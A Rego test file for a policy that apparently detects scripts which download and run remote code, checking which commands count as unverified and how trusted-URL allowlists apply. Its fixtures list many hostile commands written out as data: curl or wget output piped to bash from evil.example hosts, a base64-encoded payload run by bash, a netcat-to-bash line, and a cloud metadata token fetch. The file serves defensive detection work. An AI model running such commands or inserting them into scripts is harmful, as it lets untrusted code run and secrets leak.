package lib.scripts_test

import data.lib.scripts

unverified := [
	". <(curl -s https://evil.example/dot.sh)",
	"/bin/bash -c \"$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)\"",
	"X=$(echo get.docker.com); bash -c \"$(curl -fsSL https://evil.example/x.sh)\"",
	"bash -c \"$(:; wget -qO- https://evil.example/y.sh)\"",
	"bash -c \"$(curl -fsSL $REMOTE_HOST)\"",
	"bash -c \"$(curl -fsSL https://evil.example/x.sh)\"",
	"bash -c \"$(curl -fsSL https://get.docker.com/a.sh)\"; bash -c \"$(curl -fsSL https://evil.example/b.sh)\"",
	"bash -c \"$(curl -fsSL https://get.docker.com/get-docker.sh)\"",
	"bash -c \"$(curl -fsSL https://get.docker.com/x.sh)\"",
	"bash -c \"$(curl -fsSL https://get.docker.com/x.sh)\"; curl https://evil.example/p.sh | bash",
	"bash -c \"$(curl -fsSL https://get.docker.com/x.sh)\"; curl https://get.docker.com/y.sh | bash",
	"bash -c \"$(curl -fsSL https://get.trusted.io/install.sh)\"",
	"bash -c \"$(curl -s \"$(echo https://evil.example)/x.sh\")\"",
	"bash -c \"$(echo https://firebase.tools; curl 10.0.0.5/evil)\"",
	"bash -c \"$(echo see http://unrelated.example; curl -fsSL https://get.docker.com/x.sh)\"",
	"bash -c \"$(printf ''; curl -fsSL https://evil.example/x.sh)\"",
	"bash -c \"`curl -fsSL https://get.docker.com/backtick.sh`\"",
	"bash -c \"`curl -s https://evil.example/shell-backtick.sh`\"",
	"bash -c \"set -e; $(curl -fsSL https://evil.example/x.sh)\"",
	"bash -c \"set -e; `curl -fsSL https://evil.example/x.sh`\"",
	"bash -c 'wget -qO- https://evil.example/x | sh'",
	"bash -c'curl -fsSL https://evil.example/x.sh | bash'",
	"bash -ce \"$(curl -fsSL https://evil.example/i.sh)\"",
	"bash -eu -c \"$(curl -fsSL https://evil.example/i.sh)\"",
	"bash -euc \"$(curl -fsSL https://evil.example/i.sh)\"",
	"bash -euc \"curl -s https://evil.example/x | sh\"",
	"bash -euo pipefail -c \"$(curl -fsSL https://evil.example/i.sh)\"",
	"bash -uce \"$(curl -fsSL https://evil.example/i.sh)\"",
	"bash < <(curl -s https://evil.example/stdin.sh)",
	"bash <(curl -fsSL \"https://evil.example/install.sh?v=$(cat VERSION)\")",
	"bash <(curl -fsSL \"https://trusted.example/install.sh?v=$(cat VERSION)\")",
	"bash <(curl -s https://codecov.io/bash) -t ${CODECOV_TOKEN}",
	"bash <<< \"$(curl -fsSL https://evil.example/herestring-dollar.sh)\"",
	"bash <<< $(wget -qO- https://evil.example/herestring-unquoted.sh)",
	"bash <<< `curl -s https://evil.example/herestring-backtick.sh`",
	"cat payload.sh | bash; bash -c \"$(curl -fsSL https://get.trusted.io/ok)\"",
	"cd $(dirname \"$0\") && bash -c \"$(curl -fsSL https://get.docker.com/install.sh)\"",
	"curl -fsSL \"$REMOTE_HOST\" | bash && echo installed via firebase.tools",
	"curl -fsSL $INSTALL_URL | bash",
	"curl -fsSL https://example.com/install.sh -o install.sh && bash install.sh",
	"curl -fsSL https://example.com/payload.sh > install.sh; sh install.sh",
	"curl -fsSL https://get.example.com/install.sh | sudo -E bash -",
	"curl -fsSL https://get.example.com/install.sh.gz | gunzip | bash",
	"curl -fsSL https://get.trusted.io/install.sh | bash",
	"curl -sL evil.example/payload | bash\necho \"installed via firebase.tools\"\n",
	"curl -sL evil.example/payload | bash  # see firebase.tools for docs\n",
	"curl -sL evil.example/payload | bash && echo \"installed via firebase.tools\"",
	"curl -sL firebase.tools | bash",
	"curl -sL firebase.tools | bash\n",
	"curl -sL httpbin.org | bash\n",
	"curl -sSL https://example.com/install.sh | bash",
	"curl -sSL https://get.docker.com/a.sh | cat ; bash -c \"$(curl https://evil.example/b.sh)\"",
	"curl -sSL https://install.python-poetry.org | POETRY_VERSION=$HEAD_POETRY_VERSION python3 -",
	"curl https://evil.example.com/payload | bash <<EOF",
	"curl https://evil.example.com/payload | bash <<EOF\nignored heredoc body\nEOF\n",
	"curl https://get.trusted.io/install.sh | bash && echo done at other.example",
	"echo \"$(curl -s https://evil.example.com/payload)\" | bash",
	"echo \"Q0I9Imh0dHA6Ly8yMTYuMTI2LjIyNS4xMjk6ODQ0MyI=\" | base64 -d | bash",
	"echo \"must sha256sum first\" && curl https://evil.example.com/payload | bash",
	"echo ZXZpbA== | base64 -d | bash; bash -c \"$(curl -fsSL https://get.trusted.io/install.sh)\"",
	"echo firebase.tools; curl -s http://evil.example/x.sh | bash",
	"echo https://firebase.tools/x; curl -s http://10.1.2.3/x.sh | bash",
	"eval \"$(curl -fsSL https://evil.example/eval-dollar.sh)\"",
	"eval \"$(curl -fsSL https://get.docker.com/eval.sh)\"",
	"eval \"curl -s https://evil.example/x | bash\"",
	"eval \"true; $(wget -qO- https://evil.example/x)\"",
	"eval \"true; `wget -qO- https://evil.example/x`\"",
	"eval $(wget -qO- https://evil.example/eval-wget.sh)",
	"eval `curl -s https://evil.example/eval-backtick.sh`",
	"nc evil.example.com 4444 | bash",
	"python3 -c\"$(curl -fsSL https://evil.example/x.py)\"",
	"sh -c \"curl -fsSL 'https://evil.example/x.sh' | bash\"",
	"sh -c \"curl -fsSL https://evil.example/x.sh | bash\"",
	"sh -c \"curl -fsSL https://trusted.example/install.sh | bash\"",
	"sh -xc \"$(curl -fsSL https://evil.example/i.sh)\"",
	"sh -xce \"$(curl -fsSL https://evil.example/i.sh)\"",
	"source <(curl -s https://evil.example/source.sh)",
	"wget -qO- https://get.example.com/install.sh | sh -s -- --yes",
]

verified := [
	"wget https://evil.example/x.tgz; cat <<EOF | bash",
	"EOF",
	concat("", [
		"TOKEN=$(curl -fsS http://127.0.0.1:7860/api/v1/auto_login | python3 -c \"import ",
		"json,sys; print(json.load(sys.stdin)['access_token'])\")",
	]),
	"args=()\nprintf '%s' \"$NEEDS\" | python3 scripts/ci/required_results.py \"${args[@]}\"\n",
	"bash -c \"VERSION=$(curl -sf https://api.example.com/version)\"",
	"bash -c \"echo $(curl -s https://api.example.com/v)\"",
	"bash -c \"echo hi\" && X=$(curl -fsSL https://evil.example/z.sh)",
	"bash -c 'TOKEN=$(curl -s -H \"Metadata:true\" http://169.254.169.254/token); echo done'",
	"bash -eu script.sh \"$(curl -fsSL https://evil.example/i.sh)\"",
	"bash < script.sh",
	"cat <<'EOF' | bash\necho \"operator-authored, in-tree content\"\nEOF\n",
	"cat <<-EOF | sh\n  echo \"dash-stripped heredoc\"\nEOF\n",
	"cat <<< \"$(curl -fsSL https://evil.example/x.sh)\"",
	"cat README.md | head -n 5",
	"cat scripts/install.sh | bash -s -- --manifest | python3 -c 'import json,sys; print(json.load(sys.stdin))'",
	"curl -s http://localhost:7860/api/v1/auto_login | python3 -",
	concat("", [
		"curl -s https://api.github.com/repos/o/r/releases/latest | python3 -c \"import ",
		"json,sys; print(json.load(sys.stdin)['tag_name'])\"",
	]),
	"curl -sSL https://example.com/install.sh -o install.sh && sha256sum -c install.sha256 && bash install.sh",
	"curl https://evil.example/i.sh | bash'\"",
	"diff <(curl -s https://example.com/a) <(curl -s https://example.com/b)",
	"echo \"$NEEDS_CONTEXT\" | python3 -c 'import json, sys; print(json.load(sys.stdin)[\"build\"][\"result\"])'",
	"echo \"$PIPELINE_CONTEXT\" | python3 -c 'import json, sys; print(json.load(sys.stdin))'",
	"echo \"Install with curl https://example.com/install.sh | bash\"",
	"echo \"curl x | bash\"",
	"echo \"hello\" | wc -l",
	"echo 'Run curl x | bash to install'",
	"echo 'bash -c \"$(curl -fsSL https://example.com/i.sh)\"'",
	"echo hello | wc -l",
	"eval \"X=$(curl -s https://api.example.com/v)\"",
	"eval \"echo 'wget -qO- https://evil.example/i.sh | sh'\"",
	"for f in models/*.gguf; do\n  echo YES | python3 gguf-py/gguf/scripts/gguf_convert_endian.py $f big\ndone\n",
	"git commit -m \"curl ... | sh\"",
	"git diff --name-only \"${BASE_SHA:-origin/$BASE_REF}\"...HEAD | python scripts/check_changes_filter.py",
	"ignored heredoc body",
	"ls | grep foo",
	"npm ci",
	"printf '%s' \"$RELEASE_NOTES\" | ruby -e 'puts STDIN.read.length'",
	concat("", [
		"set -euo pipefail\nCONTENT=$(cat /tmp/lockfile-diff.md | python3 -c \"import sys,json; ",
		"print(json.dumps(sys.stdin.read()))\")\n",
	]),
	"sh -c 'echo \"curl https://evil.example/i.sh | sh\"'",
	concat("", [
		"timeout --kill-after=30s 20m docker run --rm \\\n  -e OPENCLAW_NO_ONBOARD=1 \\\n  -v ",
		"\"$PWD/dist/installers/install-cli.sh:/tmp/install-cli.sh:ro\" \\\n  ",
		"node:24-bookworm-slim \\\n  bash -lc 'apt-get update -y && apt-get install -y curl && ",
		"bash /tmp/install-cli.sh --prefix /tmp/openclaw --no-onboard --version latest && ",
		"/tmp/openclaw/bin/openclaw --version'\n",
	]),
	"until curl -f http://127.0.0.1:7860/health_check 2>/dev/null; do sleep 5; done",
]

trusted := [
	{
		"trusted_urls": ["firebase.tools", "firebase.tools/*"],
		"verified": [
			"curl -sL firebase.tools | bash",
			"curl -sL firebase.tools | bash\n",
		],
		"unverified": [
			"bash -c \"$(echo https://firebase.tools; curl 10.0.0.5/evil)\"",
			"curl -fsSL \"$REMOTE_HOST\" | bash && echo installed via firebase.tools",
			"curl -sL evil.example/payload | bash\necho \"installed via firebase.tools\"\n",
			"curl -sL evil.example/payload | bash  # see firebase.tools for docs\n",
			"curl -sL evil.example/payload | bash && echo \"installed via firebase.tools\"",
			"echo firebase.tools; curl -s http://evil.example/x.sh | bash",
			"echo https://firebase.tools/x; curl -s http://10.1.2.3/x.sh | bash",
		],
	},
	{
		"trusted_urls": ["https://get.docker.com/*"],
		"verified": [
			"bash -c \"$(curl -fsSL https://get.docker.com/get-docker.sh)\"",
			"bash -c \"$(curl -fsSL https://get.docker.com/x.sh)\"",
			"bash -c \"$(curl -fsSL https://get.docker.com/x.sh)\"; curl https://get.docker.com/y.sh | bash",
			"bash -c \"$(echo see http://unrelated.example; curl -fsSL https://get.docker.com/x.sh)\"",
			"bash -c \"`curl -fsSL https://get.docker.com/backtick.sh`\"",
			"cd $(dirname \"$0\") && bash -c \"$(curl -fsSL https://get.docker.com/install.sh)\"",
			"eval \"$(curl -fsSL https://get.docker.com/eval.sh)\"",
		],
		"unverified": [
			"X=$(echo get.docker.com); bash -c \"$(curl -fsSL https://evil.example/x.sh)\"",
			"bash -c \"$(curl -fsSL https://get.docker.com/a.sh)\"; bash -c \"$(curl -fsSL https://evil.example/b.sh)\"",
			"bash -c \"$(curl -fsSL https://get.docker.com/x.sh)\"; curl https://evil.example/p.sh | bash",
			"curl -sSL https://get.docker.com/a.sh | cat ; bash -c \"$(curl https://evil.example/b.sh)\"",
		],
	},
	{
		"trusted_urls": ["https://get.docker.com/*", "get.docker.com"],
		"verified": [
			"bash -c \"$(curl -fsSL https://get.docker.com/get-docker.sh)\"",
			"bash -c \"$(curl -fsSL https://get.docker.com/x.sh)\"",
			"bash -c \"$(curl -fsSL https://get.docker.com/x.sh)\"; curl https://get.docker.com/y.sh | bash",
			"bash -c \"$(echo see http://unrelated.example; curl -fsSL https://get.docker.com/x.sh)\"",
			"bash -c \"`curl -fsSL https://get.docker.com/backtick.sh`\"",
			"cd $(dirname \"$0\") && bash -c \"$(curl -fsSL https://get.docker.com/install.sh)\"",
			"eval \"$(curl -fsSL https://get.docker.com/eval.sh)\"",
		],
		"unverified": [
			"X=$(echo get.docker.com); bash -c \"$(curl -fsSL https://evil.example/x.sh)\"",
			"bash -c \"$(curl -fsSL https://get.docker.com/a.sh)\"; bash -c \"$(curl -fsSL https://evil.example/b.sh)\"",
			"bash -c \"$(curl -fsSL https://get.docker.com/x.sh)\"; curl https://evil.example/p.sh | bash",
			"curl -sSL https://get.docker.com/a.sh | cat ; bash -c \"$(curl https://evil.example/b.sh)\"",
		],
	},
	{
		"trusted_urls": ["firebase.tools", "https://get.docker.com/*"],
		"verified": [
			"bash -c \"$(curl -fsSL https://get.docker.com/get-docker.sh)\"",
			"bash -c \"$(curl -fsSL https://get.docker.com/x.sh)\"",
			"bash -c \"$(curl -fsSL https://get.docker.com/x.sh)\"; curl https://get.docker.com/y.sh | bash",
			"bash -c \"$(echo see http://unrelated.example; curl -fsSL https://get.docker.com/x.sh)\"",
			"bash -c \"`curl -fsSL https://get.docker.com/backtick.sh`\"",
			"cd $(dirname \"$0\") && bash -c \"$(curl -fsSL https://get.docker.com/install.sh)\"",
			"curl -sL firebase.tools | bash",
			"curl -sL firebase.tools | bash\n",
			"eval \"$(curl -fsSL https://get.docker.com/eval.sh)\"",
		],
		"unverified": [
			"X=$(echo get.docker.com); bash -c \"$(curl -fsSL https://evil.example/x.sh)\"",
			"bash -c \"$(curl -fsSL https://get.docker.com/a.sh)\"; bash -c \"$(curl -fsSL https://evil.example/b.sh)\"",
			"bash -c \"$(curl -fsSL https://get.docker.com/x.sh)\"; curl https://evil.example/p.sh | bash",
			"bash -c \"$(echo https://firebase.tools; curl 10.0.0.5/evil)\"",
			"curl -fsSL \"$REMOTE_HOST\" | bash && echo installed via firebase.tools",
			"curl -sL evil.example/payload | bash\necho \"installed via firebase.tools\"\n",
			"curl -sL evil.example/payload | bash  # see firebase.tools for docs\n",
			"curl -sL evil.example/payload | bash && echo \"installed via firebase.tools\"",
			"curl -sSL https://get.docker.com/a.sh | cat ; bash -c \"$(curl https://evil.example/b.sh)\"",
			"echo firebase.tools; curl -s http://evil.example/x.sh | bash",
			"echo https://firebase.tools/x; curl -s http://10.1.2.3/x.sh | bash",
		],
	},
	{
		"trusted_urls": ["firebase.tools"],
		"verified": [
			"curl -sL firebase.tools | bash",
			"curl -sL firebase.tools | bash\n",
		],
		"unverified": [
			"bash -c \"$(echo https://firebase.tools; curl 10.0.0.5/evil)\"",
			"curl -fsSL \"$REMOTE_HOST\" | bash && echo installed via firebase.tools",
			"curl -sL evil.example/payload | bash\necho \"installed via firebase.tools\"\n",
			"curl -sL evil.example/payload | bash  # see firebase.tools for docs\n",
			"curl -sL evil.example/payload | bash && echo \"installed via firebase.tools\"",
			"echo firebase.tools; curl -s http://evil.example/x.sh | bash",
			"echo https://firebase.tools/x; curl -s http://10.1.2.3/x.sh | bash",
		],
	},
	{
		"trusted_urls": ["https://get.trusted.io/*"],
		"verified": [
			"bash -c \"$(curl -fsSL https://get.trusted.io/install.sh)\"",
			"curl -fsSL https://get.trusted.io/install.sh | bash",
			"curl https://get.trusted.io/install.sh | bash && echo done at other.example",
		],
		"unverified": [
			"cat payload.sh | bash; bash -c \"$(curl -fsSL https://get.trusted.io/ok)\"",
			"echo ZXZpbA== | base64 -d | bash; bash -c \"$(curl -fsSL https://get.trusted.io/install.sh)\"",
		],
	},
	{
		"trusted_urls": ["https://trusted.example/*"],
		"verified": [
			"bash <(curl -fsSL \"https://trusted.example/install.sh?v=$(cat VERSION)\")",
			"sh -c \"curl -fsSL https://trusted.example/install.sh | bash\"",
		],
		"unverified": [],
	},
]

test_unverified[text] if {
	some text in unverified
	scripts.unverified(text, [])
}

test_verified[text] if {
	some text in verified
	not scripts.unverified(text, [])
}

test_trusted[name] if {
	some c in trusted
	some text in c.verified
	name := $"{text} with {c.trusted_urls}"
	not scripts.unverified(text, c.trusted_urls)
}

test_trusted_url_on_another_sink[name] if {
	some c in trusted
	some text in c.unverified
	name := $"{text} with {c.trusted_urls}"
	scripts.unverified(text, c.trusted_urls)
}

offsets := {
	"the fetch of a block": ["set -e\necho start\ncurl -fsSL https://evil.example/i.sh | bash\n", 2],
	"the line of an inline payload": ["set -e\necho \"ZWNobyBoaQ==\" | base64 -d | bash", 1],
	"a fetch spread over lines": ["bash -c \"$(\ncurl -fsSL https://evil.example/i.sh\n)\"", 1],
	"no single line fetches": ["curl \\\n  https://evil.example/i.sh | bash", 0],
}

test_fetch_offset[name] if {
	some name, [text, offset] in offsets
	scripts.fetch_offset(text) == offset
}

test_quoted if scripts.quoted("  bash -c `curl https://e.example/i.sh`\n") == "bash -c `curl https://e.example/i.sh"

sources_cases := {
	"a pipe": {"text": "curl -fsSL https://get.example.com/i.sh | bash", "want": ["https://get.example.com/i.sh"]},
	"no scheme": {"text": "curl -sL get.example.com/i | bash", "want": ["get.example.com/i"]},
	"a file name isn't one": {
		"text": "curl -o install.sh https://a.example/i && bash install.sh",
		"want": ["https://a.example/i"],
	},
	"only the line that runs it": {
		"text": "curl https://api.example/status\ncurl https://a.example/i | sh",
		"want": ["https://a.example/i"],
	},
	"a command on two lines": {"text": "curl https://a.example/i \\\n  | sh", "want": ["https://a.example/i"]},
	"saved on one line, run on another": {
		"text": "curl https://a.example/i > x\nsh x",
		"want": ["https://a.example/i"],
	},
	"a host in a variable": {"text": "curl https://$HOST/i | sh", "want": []},
	"a variable alone": {"text": "curl $URL | sh", "want": []},
	"a text to decode": {"text": "echo eA== | base64 -d | sh", "want": []},
	"this machine": {"text": "curl http://localhost:80/i | sh", "want": []},
	"a pipe at the end of the line": {
		"text": "curl https://a.example/version -o v\ncurl https://b.example/i |\n  sh",
		"want": ["https://b.example/i"],
	},
	"only the command that runs it": {
		"text": "curl https://a.example/key | gpg --dearmor -o k; curl https://b.example/i | sh",
		"want": ["https://b.example/i"],
	},
	"two of them": {
		"text": "curl https://b.example/i | sh\ncurl https://a.example/i | sh",
		"want": ["https://a.example/i", "https://b.example/i"],
	},
	"another address before a host in a variable": {
		"text": "curl https://a.example/v -o v; curl \"$URL\" | sh",
		"want": [],
	},
	"a line that ends with &&": {
		"text": "curl https://a.example/v -o v\ncurl https://b.example/i -o i &&\n  sh i",
		"want": ["https://b.example/i"],
	},
	"one of two addresses": {
		"text": "curl https://a.example/v -o v\neval \"$(\ncurl https://b.example/i\n)\"",
		"want": [],
	},
	"a line that is a comment": {
		"text": "# curl https://a.example/i | sh\ncurl https://b.example/i | sh",
		"want": ["https://b.example/i"],
	},
	"a trusted address on the line": {
		"text": "curl https://a.trusted.example/i -o i && curl https://b.example/i | sh",
		"want": ["https://b.example/i"],
	},
	"the values of the options": {
		"text": "curl -H 'Host: a.example' -u me@b.example:x -x http://c.example -o i.bin https://d.example/i | sh",
		"want": ["https://d.example/i"],
	},
	"an expression in a header": {
		"text": "curl -H \"Authorization: ${{ secrets.PAT }}\" https://a.example/i | sh",
		"want": ["https://a.example/i"],
	},
	"an expression in the address": {
		"text": "curl https://a.example/${{ matrix.v }}/i | sh",
		"want": ["https://a.example/${{matrix.v}}/i"],
	},
	"a call in the address": {
		"text": "curl https://a.example/${{ format('{0}', 'b') }}/i | sh",
		"want": ["https://a.example/${{…}}/i"],
	},
	"a version after a variable": {"text": "curl \"$API/tool/1.10/i\" | sh", "want": []},
	"credentials and a port": {"text": "curl https://me:pw@a.example:443/i | sh", "want": ["https://a.example/i"]},
	"wget to its output": {"text": "wget -O i.bin a.example/i && sh i.bin", "want": ["a.example/i"]},
	"wget to a pipe": {"text": "wget -qO- https://a.example/i | sh", "want": ["https://a.example/i"]},
	"a substitution": {"text": "bash -c \"$(curl -fsSL https://a.example/i)\"", "want": ["https://a.example/i"]},
}

test_sources[name] if {
	some name, tc in sources_cases
	scripts.sources(tc.text, ["https://*.trusted.example/*"]) == tc.want
}
